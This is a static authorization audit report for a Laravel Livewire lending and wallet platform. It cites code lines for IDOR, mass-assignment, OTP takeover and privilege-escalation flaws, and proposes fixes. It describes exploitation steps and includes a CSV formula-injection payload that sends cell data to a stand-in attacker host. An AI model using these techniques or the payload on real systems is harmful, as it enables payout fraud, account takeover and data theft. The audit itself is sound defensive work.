# AUTHZ-LIVEWIRE audit (area: authz-livewire) — read-only, code-evidence only

Scope covered: all 131 classes in app/Livewire/** enumerated and either read in full or covered by exhaustive grep (see section 4 for the short list not read in full),
RecordAccess, routes/*, config/permissions.php + roles.php, all models' $guarded/$fillable, exports, raw SQL, Blade `{!!`, WithDataTable, Livewire config/versions (Livewire 3.8.11).
Nothing was executed (no tests, no DB). Every finding below is from reading the cited lines.

## Cross-cutting facts established
* Livewire 3.8.11: Eloquent-model public properties cannot be mutated by the client (vendor/livewire/livewire/src/Features/SupportModels/ModelSynth.php:74-76 throws) and are rehydrated from the checksummed snapshot (key only). So `public Model $x` props are NOT the IDOR vector here; **scalar/array public props are** (ids, bool "show" flags, arrays bound to forms/reveal lists).
* Only 3 `#[Locked]` usages in the whole app (Public/GuarantorSign.php:24,27,30). 66 other public scalar id-like props are unlocked. Most are re-validated by tenant-scoped findOrFail, but see AUTHZ-01/05/07.
* No `Livewire::addPersistentMiddleware()` anywhere. Livewire's default persistent list does not include `type:*` (EnsureUserType), `feature:*`, `throttle:*`. So `/livewire/update` requests skip them (AUTHZ-11). `SetTenantContext` and `RequireMfa` are in the `web` group and DO run.
* Every model uses `$guarded`, none uses `$fillable`. Sensitive columns that are NOT guarded: User(status, must_change_password, customer_id, vendor_id, locked_until, failed_login_attempts), Customer(cnic, mobile, branch_id, assigned_officer_id, risk_rating, corporate_client_id, origin_vendor_id, client_type, cif_no, activated_at), Vendor(iban, bank_name, account_title, markup_share_pct, is_merchant, merchant_code, kind, code, source), Tenant(everything except id: status, features, code, is_demo, suspended_at, base_currency, wallet_safeguarding_model), Role(is_system, scope), LoanApplication(approved_*, loan_officer_id, branch_id), LoanAccount(all), Document(status, verified_by, path), Lead(status, assigned_to).

---------------------------------------------------------------------------------------------------
## 1. FINDINGS

### AUTHZ-01 — Unmasked CNIC/mobile for users without `customers.view_sensitive` via client-controlled `revealed` array (High, confidence High, FAIL) — PT-AUTH-06
* app/Livewire/Ops/Customers/Index.php:30 `public array $revealed = []` (unlocked); :94 `'revealedIds' => array_flip($this->revealed)`; view resources/views/livewire/ops/customers/index.blade.php:26-28 `@php($show = isset($revealedIds[$c->id]))` then prints `$c->cnic` and `$c->mobile` when `$show`. The permission check and audit live only in `reveal()` (:50-56), which the attacker never calls.
* Role: any user with `customers.view` (loan_officer, branch_manager, cro, customer_support …) – no sensitive permission needed.
* What happens: `$wire.revealed = [1,2,3,…]` (or `$wire.set`) makes the list render full CNIC and mobile for all listed customers on the page; no `customer.sensitive_revealed` audit row; bypasses the masking that RecordAccess/roles intend; page size can be inflated (AUTHZ-08) to dump everything in scope.
* Root cause: authorization decision stored in client-writable state and not re-checked at render.
* Fix: `#[Locked]` on `$revealed`, and in render `revealedIds = $sensitive ? array_flip($this->revealed) : []`.
* Test: as loan_officer, call `set('revealed',[id])` in Livewire::test; assert masked output and no unmasked CNIC in HTML.

### AUTHZ-02 — Tenant mass assignment: tenant admin can rewrite platform-owned tenant columns (High, High, FAIL) — PT-AUTH-07 / PT-AUTH-05
* app/Livewire/Ops/Admin/Configuration.php:48 `public array $brand`; :275-287 `saveBrand()` validates only 10 named keys then `$t->fill(collect($this->brand)->map(…)->all())` (:282). Tenant `$guarded = ['id']` (app/Models/Tenant.php:14). Extra keys survive validation.
* Role: `config.manage` (tenant_admin).
* What happens: adding `brand.features = ["lms","dfs","wallet","fms","vendor_portal","staff_lending","bill_payments"]` grants modules the platform did not entitle (RequireFeature reads `features`); `brand.status/suspended_at` (self-suspend/unsuspend), `brand.code` (changes tenant entry code/login URL/webhook path), `brand.is_demo` (flips Simulation::enabled gating), `brand.wallet_safeguarding_model`, `brand.base_currency`, `brand.license_ref`. Audited via Auditor::changes but not prevented.
* Contrast: the platform side correctly allow-lists (Services/Platform/TenantAdministration.php:17-23, :36).
* Fix: `$t->fill(Arr::only($this->brand, [...10 validated keys]))` (or validated()), never the raw array.
* Test: tenant admin `set('brand.features',[…])` -> tenant features unchanged.

### AUTHZ-03 — Vendor portal user can change payout bank details directly (High, High, FAIL) — PT-AUTH-07 / PT-AUTH-09
* app/Livewire/Vendor/Profile.php:34-42: `$v->fill(array_map(…, $this->contact))` with public `array $contact` (:19). Vendor `$guarded` = id, tenant_id, status, approved_by, approved_at (app/Models/Vendor.php:18) so `iban`, `bank_name`, `account_title`, `markup_share_pct`, `is_merchant`, `merchant_code`, `kind`, `business_name`, `code` are fillable. Only owner_name/phone/email/address/city are validated.
* The class docblock (:12-16) states bank changes must go through an audited request "to prevent payout redirection fraud" — that control is bypassed by adding `contact.iban`.
* Role: any vendor-portal user. Impact: disbursements/vendor payments (Disbursement recipient = vendor IBAN) redirected to attacker account; commission (`markup_share_pct`) and merchant flags self-set.
* Fix: `Arr::only($this->contact, ['owner_name','phone','email','address','city'])`.
* Test: vendor user `set('contact.iban', 'PK…')` then `saveContact` → vendor.iban unchanged.

### AUTHZ-04 — Verified customer identity data can be rewritten without maker-checker (High, High, FAIL) — PT-AUTH-07
Two entry points into `OnboardingService::updateProfile()` which does `$c->fill($data)` with caller arrays and only blocks CNIC changes after KYC pass (app/Services/Kyc/OnboardingService.php:71-84):
* Customer portal: app/Livewire/Customer/Onboarding.php:130 `savePersonal`, :158 `saveAddress` — no "KYC already passed / pending review" guard (the API twin has `assertEditable`, Api/V1/Customer/OnboardingController.php:55-60 and uses `$request->validate()` output only). The UI hides the step in `goTo()` (:103-111) but the methods are directly callable. After e-KYC passes a customer can change `full_name`, `date_of_birth`, `father_husband_name`, gender, income figures (DBR inputs) directly, bypassing the CustomerChangeRequest + `customers.approve_changes` flow (Customer/Profile.php:112-124). Because `$this->personal`/`$this->address` are raw public arrays, extra keys also reach fill(): `mobile` (bypasses ContactChangeService OTP), `branch_id`, `assigned_officer_id`, `corporate_client_id` (staff-lending linkage), `origin_vendor_id`, `client_type`, `risk_rating`, `cif_no`, `activated_at`, `onboarding_step`. (Customer guarded only: id, tenant_id, kyc_status, aml_status, aml_risk, is_blacklisted, status — app/Models/Customer.php:22.)
* Staff: app/Livewire/Ops/Customers/Show.php:90-98 `saveEdit` passes `array_map(… $this->edit)` (public array, only email/city/address/income validated) → same sink; any `customers.update` holder (loan_officer) can set `edit.full_name`, `edit.date_of_birth`, `edit.cnic` (pre-KYC), `edit.branch_id` (move customer into own branch to defeat branch scoping), `edit.assigned_officer_id`, `edit.risk_rating`.
* Also app/Livewire/Customer/Onboarding.php:194 `$existing->update($data)` with raw `kin` array: `kin.customer_id` can re-parent the kin row to another customer (NextOfKin guarded id,tenant_id only).
* Fix: allow-list inside `updateProfile()` (Arr::only of the form fields per caller), add the KYC-state guard in the Livewire methods, never pass raw public arrays.

### AUTHZ-05 — Unlocked `$userId` in customer Register lets an unauthenticated caller target any user for OTP issue + login (High if demo_mode, Medium otherwise; confidence Medium, PARTIAL) — PT-AUTH-06
* app/Livewire/Customer/Auth/Register.php:39 `public ?int $userId`; :71-76 `resend()` issues a registration OTP to `User::findOrFail($this->userId)->mobile`; :78-98 `verify()` verifies OTP for that user's mobile then `Auth::login($user)`. No check that the user is the account created in this component, is a customer, or is unverified. Tenant global scope limits to the entry tenant but includes staff/vendor users.
* An attacker registers a throwaway account to reach step 2, then sets `userId` to a victim id (sequential ints). `resend` SMS-bombs the victim (30 s throttle). When `AMCL_DEMO_MODE=true` the OTP is returned to the page (OtpService.php:46 `return config('integrations.demo_mode') ? $code : null`; Register.php:74 assigns it to public `$demoOtp`), so the attacker reads the code and `verify` logs in as the victim (customer or staff, no password/MFA) — full account takeover. With demo_mode off it needs OTP guessing (5 tries/code, new code each 30 s) – low probability but still no password.
* Fix: `#[Locked] public ?int $userId` (set only server-side), additionally require `type === customer && mobile_verified_at === null`.

### AUTHZ-06 — Tenant Admin can grant itself any permission / impersonate approvers; SoD only exists as role defaults (High, High, FAIL/NEEDS DECISION) — PT-AUTH-05
* app/Livewire/Ops/Admin/Roles.php:53-72 `save()`: any `roles.manage` user may add any tenant permission to any role including the role they hold (tenant_admin editable, only ADMIN_ESSENTIAL force-added, :52-56). No "cannot grant what you do not hold" ceiling, no second-approver, no step-up. config/roles.php:20-22 says Tenant Admin "holds NO operational decision rights by default (segregation of duties)" — that is bypassed by one save (`approvals.act`, `fms.journals.post`, `disbursements.initiate`, `kyc.review`, `wallet.reverse`, …). `UserAdminService::syncRoles` blocks only changing your *own user→role* mapping (:66-77), not role contents.
* Second route: Users::save→UserAdminService::create (:26-44) lets `users.manage` create a staff user with any tenant role and **returns the temp password to the admin** (Users.php:126-132, tempPassword public prop shown in UI); `users.reset_password` → AuthService::adminReset returns the temp password to the admin (AuthService.php:103-114; Users.php:151-158). MFA does not help: the admin enrolls their own authenticator when "the user" first logs in. Net: an admin can log in as any approver/finance user.
* Third route: Configuration saveGroup (:92-157) lets `config.manage` set `security.staff_mfa_required=false`, `finance.journal_requires_approval=false`, `vendor_payment_requires_approval=false`, `reconciliation_requires_approval=false` (TenantSettings DEFAULTS lines 38-52) with no second approval.
* All are audited (roles.permissions_changed, users.created, users.password_reset_forced) but not prevented.
* Fix options (decision needed): permission ceiling for grants; maker-checker for role permission changes and security/finance toggles; deliver temp passwords out-of-band (never to the admin screen); disallow admin assigning roles containing permissions it lacks.

### AUTHZ-07 — Display-state ids (unlocked) render other records with no authorization at render time (Medium, High, FAIL) — PT-AUTH-04 / 06 / 08
* Ops/Disbursements/Index.php:130 and :153: `confirmId` / `releaseId` (public ?int, :32, :68) are fed straight into `LoanApplication::…->find()` / `Disbursement::…->find()` in `render()` with no RecordAccess and no `disbursements.initiate`. View lines 77-104 print customer name, application no, net payout and the **full recipient IBAN** (vendor iban / customer linked-bank iban / wallet no). Any `disbursements.view` user (branch_manager, manager_operations, finance_officer…) can set the id to an application of another branch and read it. (Actions initiate/release/decline DO re-check RecordAccess: :51-52, :111-112.)
* Ops/Kyc/Index.php:59,115: `reviewId` (public) → `Customer::find` + `evidence()` (NADRA result, face score, OCR-vs-profile diff incl. father name/DOB/address) rendered in a modal for any user that passed mount (`kyc.view` is enough; `kyc.review` is only checked in `open()`), for customers outside branch scope.
* Same pattern, lower impact: Ops/Approvals/Index.php `selectedId` (see AUTHZ-10).
* Fix: `#[Locked]` on these ids, and re-run the same authorization (`RecordAccess::canViewApplication`, permission) inside render.

### AUTHZ-08 — Client-controlled page size defeats export permission/audit (Medium, High, FAIL) — PT-OPS-08 / PT-OPS-09
* app/Livewire/Concerns/WithDataTable.php:23 `public int $perPage = 15` (unlocked). 22 list components call `paginate($this->perPage)` (Ops: Applications, Loans, Customers, Wallets, WalletTransactions, Payments, Disbursements, Collections, Recovery, Leads, Complaints, Users, Vendors, StaffLending, Journals, FieldVisits…; Vendor: Orders/Items/Payments; Platform Tenants).
* A user without `customers.export` / `reports.export` can `set('perPage', 100000)` and obtain the entire branch-scoped list (same columns as the CSV) with no `*.exported` audit entry; also an unbounded-query DoS. Negative/zero values throw 500.
* Fix: `#[Locked]` or clamp in `updatedPerPage()` (e.g. 10/15/25/50 allow-list).

### AUTHZ-09 — CSV/formula injection not neutralised in any export (Medium, High, FAIL) — PT-OPS-08
* No sanitiser exists (grep for formula/escape: none). Raw `fputcsv` of free-text/attacker-controlled values at: Ops/Customers/Index.php:77-84 (full_name — customers self-register — city, branch), Ops/Loans/Index.php:64-72, Ops/Applications/Index.php:84-92, Services/Reports/CsvExport.php:21-23 (9 callers: Lending/Financial/Wallet/Regulatory reports, Journals, AccountLedger, Tax; narration/vendor/account names), Http/Controllers/Ops/AuditExportController.php:26-31 (actor name, `reason`, free text), Customer/Transactions.php:64-66 (counter-party `description`, another customer's note).
* A customer named `=HYPERLINK("http://evil/?"&A1,"x")` or `@SUM(...)` executes when staff open the portfolio/customer export in Excel.
* Fix: central `safeCell()` prefixing `'` to cells starting with `= + - @ \t \r` (and control chars) used by all six paths.
* Also note: all exports run `->get()` unbounded (no row cap): Customers/Loans/Applications exports.

### AUTHZ-10 — Approval inbox shows any approval request to any `approvals.act` holder (Medium, High, FAIL) — PT-AUTH-08
* app/Livewire/Ops/Approvals/Index.php:47-55 `select(int $id)`: `ApprovalRequest::findOrFail($id)` (no actionability/branch/module check); :101-102 the `all` tab lists every pending request of every type; render `summary()` (:129-155) prints loan customer/amount, payroll gross/net/headcount, journal narration + lines, vendor payment, charity beneficiary, write-off amount; `readiness` exposes KYC/AML/bureau/visit status of any loan application.
* Example: branch_manager (has approvals.act; no fms.view, no applications.view_all) sees payroll totals, JV narrations and other branches' applicants. Decisions are still guarded by ApprovalEngine::canAct (role/stage, SoD, ApprovalEngine.php:107-135).
* Fix: restrict `select`/`all` to requests the user may act on or may view under the module's own permission + RecordAccess.

### AUTHZ-11 — Livewire update requests bypass `type:`/status/feature/throttle middleware; no session kill on status change (Medium, Med-High, PARTIAL) — PT-AUTH-05 / PT-AUTH-06
* bootstrap/app.php and routes: portal groups use `type:*`, `feature:*`, `throttle:money`; Livewire's /livewire/update only re-applies its default persistent list. Consequences: (a) EnsureUserType's `status !== Active → logout` (EnsureUserType.php:17-20) and `must_change_password` redirect never run for component actions; staff are safe because `hasPermission()` requires Active (User.php:112-120) but **customer and vendor components check only type/ids** (Customer/Concerns/CustomerContext.php:17-24, Vendor/Concerns/ResolvesVendor.php:11-18). A suspended/archived customer or vendor user (UserAdminService::changeStatus does not purge sessions, :92-106; no session invalidation code exists in app/) keeps transacting on already-rendered pages (snapshots do not expire). (b) `throttle:money` on `/app/pay` (routes/customer.php:18) is not applied to `pay()`/wallet actions. (c) feature flag removal does not stop open components (Low).
* Fix: `Livewire::addPersistentMiddleware([EnsureUserType::class, RequireFeature::class, …])` or check `status === Active` in `CustomerContext::user()`/`ResolvesVendor::vendor()`; invalidate sessions on suspension; rate-limit money actions inside the services.

### AUTHZ-12 — Customer can upload any document type to any of own applications, superseding verified documents (Medium, High, FAIL) — PT-AUTH-06
* app/Livewire/Customer/Applications/Apply.php:179-187 `saveDocument(int $typeId)`: `DocumentType::findOrFail($typeId)` (any type: agreement, KFS, loan, field, vendor …), target `$this->app()` = `own(LoanApplication::find($this->application))` where `application` is a public #[Url] int – so any own application regardless of status (the `isEditableByCustomer` check exists only in mount/removeGuarantor). DocumentStore::record (Documents/DocumentStore.php:67-82) marks the previous same-type document `superseded`. A customer can therefore supersede a verified/generated staff document on an approved/disbursed application, or satisfy a staff-only requirement. Compare Customer/Documents.php:25 which restricts categories.
* Fix: restrict to the product's required applicant document types and `isEditableByCustomer()`; lock `application`.

### AUTHZ-13 — Wallet PIN brute force via "change PIN"; weak step-up on linked-bank and limits (Medium, High, FAIL)
* app/Livewire/Customer/Wallet/Settings.php:37-52 `savePin`: current-PIN check is a bare `Hash::check` with no attempt counter, no `walletBlocked()` and no throttle, so the 5-attempt lockout (WalletScreen::blockReason, `pin_attempts >= 5`) is bypassable; 4-digit PIN = 10^4 guesses by a stolen/unlocked session. :69-75 `link()` adds a withdrawal destination bank account with no PIN/OTP; :56-64 `saveLimit` allows raising the daily limit back to the tenant default although the docblock says "only lower" (an institution-imposed reduction can be self-reverted) and does not check wallet status.
* Fix: route all PIN checks through the same counted verifier, require PIN/OTP for linking, enforce "lower only".

### AUTHZ-14 — Branch/assignment/vendor scoping gaps in RecordAccess and screens (Medium, High, PARTIAL + NEEDS DECISION) — PT-AUTH-08 / PT-AUTH-09
RecordAccess read fully (app/Policies/RecordAccess.php). Mental test results:
* applicationsQuery/loansQuery/Customers\Index::scopeForUser: **fail-open when `branch_id` is null** (`! $user->branch_id` → unrestricted, :32, :45, Customers/Index.php:41). Branch scoping keyed on `applications.view_all` even for loans and customers (:45) — there is no `loans.view_all`/`customers.view_all`.
* Loan officers see their whole branch's applications (`branch_id OR loan_officer_id`, :36) not only assigned ones (PT-AUTH-08 "another officer's assigned"): NEEDS DECISION.
* No branch scoping at all for: field visits (`canViewVisit` = `field_visits.view` → all branches, :78-81; loan_officer holds it), wallets (Ops/Wallets/Index+Show), wallet transactions, payments, complaints, reports (Lending report `branch_id` is only a filter: Reports/Lending.php:27-40 / LendingReports.php:31), Applications/Create customer search (Ops/Applications/Create.php: `pickCustomer`/`matches` use unscoped `Customer::`, search includes cnic/mobile) so a branch user can start applications for another branch's customers, KYC queue.
* canDownload (:84-118): staff with `documents.view` can download any tenant document by id regardless of branch or owner type (incl. JournalVoucher support files, Vendor docs, other branches' customers' non-sensitive docs); the "sensitive" list is hard-coded to 4 type codes though document types are tenant-configurable. **Vendor users** (:99-105) may download *every* document attached to any application of their vendor (agreements, KFS, customer-uploaded income/bank docs, staff evidence) via /documents/{id}, contradicting the vendor-portal rule "no credit, bureau or AML details" (Vendor/Orders/Show.php:62 shows only own uploads). canViewCustomer vendor branch (:72) is unused.
* Fix/decision: define branch scope per module; replace null-branch fail-open with fail-closed; owner-type-specific rules in canDownload (vendor: only own uploads).

### AUTHZ-15 — Public vendor onboarding form mass-assigns arbitrary Vendor columns (Medium, High, FAIL) — PT-AUTH-07
* app/Livewire/Public/VendorRequest.php:73 `new Vendor(array_merge($this->form, [...]))` (unauthenticated). Validation covers 13 keys; others flow in: `markup_share_pct` (commission), `is_merchant`, `merchant_code`, `pricing_notes`, `rejection_reason`, `cnic`-adjacent fields; unbounded string lengths cause 500s. Status is forced `pending` and `code/kind/source/preferred_payment_method` are overridden by the second array, so approval by staff is still required, but commercial terms can be pre-seeded.
* Fix: `Arr::only($this->form, array_keys(validated rules))`.

### AUTHZ-16 — Platform queue retry/forget under a read permission (Low-Medium, High, FAIL)
* app/Livewire/Platform/Queues.php:19-31 `retry`/`forget` need only `platform.health.view`, which `platform_support` holds (config/roles.php:16). Support can replay any tenant's failed financial job or permanently delete failed-job records (QueueHealth.php:32-44). Add a `platform.queues.manage` permission.

### AUTHZ-17 — Search oracle on masked identifiers (Low, High, FAIL)
* Ops/Customers/Index.php:62 `applySearch([... 'mobile','cnic' ...])` and Applications/Create.php search: users lacking `customers.view_sensitive` can confirm a full CNIC/mobile by searching for it (result row appears while columns are masked). Restrict cnic/mobile search to sensitive-permission holders or require exact-match audited lookup.

### AUTHZ-18 — Cross-tenant ids accepted by `exists:` rules (Low, High, FAIL) — tenant integrity
* Laravel's `exists:` bypasses global scopes. Ops/Loans/Transfer.php:48 `toBranch exists:branches,id` / `toOfficer exists:users,id` → `ServicingService::transferPortfolio` verifies only that the officer is staff in tenant (:204) and never validates the branch (:218 sets `branch_id` blindly) → loans can be pointed at another tenant's branch id (cross-tenant FK + existence oracle). Same pattern: Ops/Products/Show.php:57 and Create.php:42 (`parent_id`, `loan_category_id`), Ops/Customers/Show.php:137 (later scoped findOrFail, OK), Applications/Create `fund_id` (no validation at all). Use `Rule::exists(...)->where('tenant_id', …)` or scoped `findOrFail`.

### AUTHZ-19 — Other raw-array → fill()/create() sinks (Low each; list for the guard rule) — PT-AUTH-07
All accept public arrays containing keys beyond the validated set; individually require a privileged role:
Ops/Admin/Configuration.php:165 `Holiday::create($this->holiday)`, :193 category, :206 `BlacklistEntry::create($this->blacklist + ['added_by'=>…])` (left operand wins: `added_by`/`is_active` spoofable → audit-attribution forgery), :255 DocumentType fill; Ops/Admin/Content.php:73,117; Ops/Admin/Workflows.php:93,142,157; Ops/Admin/Organization.php:166 (Employee `emp`), Ops/Leads/Index.php→LeadService.php:33 (`$data + [...]`: caller-supplied `status`, `branch_id`, `assigned_to`, `lead_no`); Ops/Vendors/VendorForm→VendorAdminService.php:31,42 (`code`, `source`, `rejection_reason`); Ops/StaffLending/Show→StaffLendingService.php:25,38 (`corporate_client_id`, `customer_id` on CorporateStaff); Ops/Products/Show.php:60; Ops/Customers/Create.php:96-104 (`corporate_client_id`, `risk_rating`, `origin_vendor_id`). Systemic fix: `$fillable` on models or `Arr::only` at every sink.

### AUTHZ-20 — User admin status/unlock actions not restricted to staff/vendor users (Low, High, FAIL)
* Ops/Admin/Users.php:133,137,143: `openStatus/changeStatus/unlock` use `User::findOrFail($id)` (no `whereIn('type',[staff,vendor])`, unlike `edit`/`resetPassword` at :70,:150). `users.manage` can suspend/archive (soft-delete) or unlock **customer login accounts** by tampering with `statusUserId`/id.

### AUTHZ-21 — OTP and temp secrets placed in public props; OTP exposure gated by global flag only (Low, High, PARTIAL)
* OTP returned and bound to public `$demoOtp` in 8 components (Customer Register/ForgotPassword/Onboarding/Profile/Applications Show, Public/GuarantorSign) keyed on `config('integrations.demo_mode')` (OtpService.php:46) instead of `Simulation::enabled()` (demo mode AND `tenants.is_demo`, Payments/Simulation.php:15-24, rule "QA S5"). A non-demo tenant on a demo-mode deployment leaks OTPs (password reset, e-sign, contact change). ForgotPassword.php:45 also returns the OTP only if the account exists (enumeration in demo mode). Temp passwords are held in public props (Users.php:63,66; Platform/Tenants/Show.php:32) – shown once by design but serialized in the snapshot.
* Temp passwords are `'Tmp#'.random_int(100000,999999).'aA'` (≈20 bits; UserAdminService.php:30, AuthService.php:108) — acceptable only because must_change_password + lockout; note for the auth agent.

### AUTHZ-22 — Notification redirect accepts protocol-relative URLs (Info)
* Shared/NotificationBell.php:27 and customer/notifications.blade.php:40: `str_starts_with($url,'/')` accepts `//host`. All current `url` values are server-generated (grep), so not exploitable today.

---------------------------------------------------------------------------------------------------
## 2. VERIFIED PASS controls
* Portal gating: routes/web.php:44-50 (auth + type:staff|customer|vendor|platform + feature:*), MFA enforced for Livewire updates (RequireMfa.php:27-29).
* Tenant isolation of route-model binding/queries: SetTenantContext prepended before SubstituteBindings (bootstrap/app.php:23-24); BelongsToTenant global scope + creating/updating guards (Models/Concerns/BelongsToTenant.php:20-44). Client cannot set Eloquent-model public props (Livewire ModelSynth.php:74-76).
* Sort/search: all 17 `applySort()` calls pass an allow-list (grep: none without); no `orderBy($userValue)`; raw SQL (`selectRaw/whereRaw/orderByRaw`) contains no user input (all bound or constant; LendingReports.php:113-125 maps `$by` via match).
* Blade XSS: only 5 `{!!` in views (components/dl.blade.php:4 uses `e()`, tenants/show.blade.php:73, payments/index.blade.php:59, applications/show.blade.php:252, tenant-landing.blade.php:19 `e()` before preg_replace); no x-html/innerHTML/markdown rendering; wire:click interpolations are enum/uuid/alpha_dash values.
* Ops/Applications/Show: mount need+RecordAccess (:107-108); every action has need(); child records re-fetched scoped to the application (:249, :345, :380, :389, :395); delegate target re-validated in ApprovalEngine.php:170.
* Bulk actions per-record: Recovery/Index.php:67-69, Loans/Transfer.php:49-50, Collections (loanIds() applied to remind/openPay/recordPayment :70-93), Disbursements initiate/release/decline RecordAccess (:51-52,:111-112) + stepUp on release (:90).
* Field visits: officer actions locked to assignee (FieldVisits/Show.php:54-58), index limited to own for non-supervisors (Index.php:36-44).
* Customer portal ownership: `own()`/`customer()` anchoring (CustomerContext.php:17-40), Applications/Show, Financing/Show, Support/*, Transactions export & wallet `ownTxn`, Pay (`own()` in pay/updatedLoan/render for payment), Notifications (user()->notifications()), receipts/AgreementPreview controllers (ownership abort), DocumentController canDownload + audit.
* Vendor portal queries anchored on vendor_id (ResolvesVendor.php:11-18; Orders/Index.php:28-31; Orders/Show.php:27-34,43-49; Items.php:78-80; Documents.php type allow-list; Payments.php).
* GuarantorSign: `#[Locked]` ids/hash, signed+throttled route (routes/public.php:11-13, GuarantorSign.php:24-31), OTP-bound signing.
* Platform: every action `need()`; SupportAccess dual control + own-grant check (SupportAccessService.php:50-62, :104-106); tenant profile/feature updates allow-listed (TenantAdministration.php:17-23,36).
* Finance module: every action carries need(); maker/checker/step-up in Journals/Show.php:56-71, Payables.php:86-100, Periods; FinanceAdminService allow-lists (saveFund :183, saveCostCenter :92, updateBankAccount :161; approveBudget SoD :265-271); Journals/Editor creator-only (:44-45).
* Role administration: permissions validated against `Permission::where('scope','tenant')` (Roles.php:62), roles tenant-scoped (:34-36), system roles undeletable (:106-109), last-admin guard and no self role/status change (UserAdminService.php:66-77,98-100,120-126), all staff user fields via allow-list (:32-35,53).
* Data allow-lists done right: WalletService.php:137 (limits), ApplicationService.php:114-116 (terms) and :129 (guarantor), VendorOrigination, Customer/Profile requestChange rules, API controllers use `validate()` output.
* Integrations screen: secrets masked on load (Integrations.php:60-67), provider allow-list (:34-35,41), live mode needs `integrations.go_live` (:96-100).
* Permission catalogue consistency: all 106 keys in config/permissions.php are referenced in code and every key passed to need()/hasPermission()/hasAnyPermission() exists in the catalogue (script comparison, 0 undefined).
* Uploads: every Livewire upload handler validates `file|max:5120|mimes:…` (Ops Applications/Customers/FieldVisits/Vendors/Journals, Customer Onboarding/Apply/Documents/Orders, Vendor Documents/Orders, Public VendorRequest) and DocumentStore re-checks finfo MIME + size (DocumentStore.php:30-36); temp upload throttle default 60/min (config/livewire.php:70).
* Exports with authz+audit: CsvExport.php:12-14 (reports.export + audit), AuditExportController.php:15-24, Customers/Index export `customers.export` + audit (:68-71).
* AuditLog immutability at model level (AuditLog.php:24-25).
* Webhook/Broadcast channel authorization (routes/channels.php) correct for the three channels.

---------------------------------------------------------------------------------------------------
## 3. NEEDS DECISION
1. Is it acceptable that Tenant Admin can edit its own role / create-and-reset approver accounts (AUTHZ-06)? If SoD is a hard requirement: permission ceiling, maker-checker on role changes + security/finance toggles, no temp-password disclosure to admin.
2. Branch-scoping model (AUTHZ-14): per module? fail-closed for null branch? loan officers: whole branch or assigned only? separate `loans.view_all`/`customers.view_all`? branch restriction for reports, wallets, visits, documents?
3. What may a vendor see/download for its own orders (documents beyond its own uploads, customer identity)?
4. Vendor bank/IBAN change by `vendors.manage` single step (VendorAdminService.php:41-47 audits only) vs vendor-portal rule of verified request: require `vendors.approve` second person?
5. Customer daily-limit self-service: lower-only (docblock) or up to tenant default (code)?
6. Should blacklist removal (Configuration::deactivateBlacklist) be maker-checker? Should platform_support be able to retry failed jobs?
7. Should demo-mode OTP disclosure require a demo tenant (Simulation::enabled())?
8. Should `reports.lms` be branch-restricted for branch roles (PT-OPS-07)? Currently aggregates for all branches.

## 4. NOT examined / limitations
* Static review only; nothing executed, no Livewire::test runs, no DB inspection — every finding is "by code reading" (High confidence where the sink and the missing guard are both visible).
* Components not read line-by-line (covered only by exhaustive grep/scan of public methods, need()/hasPermission presence and sinks): Customer/Home, Customer/Wallet/Overview, Customer/Products/*, Customer/Applications/Index, Customer/Financing/Index, Vendor/Dashboard, Platform/Dashboard, Platform/Health, Platform/Tenants/Index, Ops/Products/Create + ProductTermsForm, Ops/StaffLending/Index, Ops/Vendors/Index, Ops/Loans|Applications Index (read partially), Auth/PlatformLogin, Ops/Finance/{Dashboard,Islamic,Provisioning,Receivables,Reconciliation,Assets,Funds,Treasury,Payroll,Expenses} (permission shape verified, service internals not).
* Service-layer business rules (ApprovalEngine internals, WalletService/WalletLedger, GeneralLedger, PaymentOrchestrator, ReadinessService) were only read where needed to confirm an allow-list/guard; other agents own them.
* Views were not read file-by-file: XSS conclusions rest on grep of `{!!`, x-html, innerHTML, wire:click interpolation, href interpolation and inline scripts.
* API (/api/v1) controllers, DocumentStore storage layout/path handling, auth/session fixation/MFA flows, webhook HMAC — out of scope here.
* Dynamic confirmation of AUTHZ-01/05/07/08 via Livewire::test would be quick wins for the remediation phase.
